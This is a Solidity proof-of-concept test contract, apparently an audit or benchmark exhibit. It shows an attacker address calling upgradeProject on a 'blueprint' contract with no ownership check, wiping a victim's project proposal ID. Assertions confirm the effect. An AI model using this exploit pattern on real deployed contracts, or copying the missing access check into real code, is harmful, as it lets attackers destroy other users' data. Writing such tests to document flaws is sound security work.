// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L03b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);

        bytes32 projectId = bytes32(uint256(0x1234));

        // Victim creates a project with a proposal request (normal use).
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "serverURL");

        (, bytes32 beforeProposalID, ) = blueprint.getProjectInfo(projectId);
        assertTrue(beforeProposalID != bytes32(0), "proposal not set");

        // Attacker calls upgradeProject directly: hasProject only checks existence,
        // there is no ownership check, so the attacker wipes the victim's project.
        bytes memory data = abi.encodeWithSelector(bytes4(keccak256("upgradeProject(bytes32)")), projectId);
        bool ok = _bypass("permissionlessUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: victim's requestProposalID is zeroed by the attacker.
        (, bytes32 afterProposalID, ) = blueprint.getProjectInfo(projectId);
        assertEq(afterProposalID, bytes32(0), "proposal not wiped");
    }
}
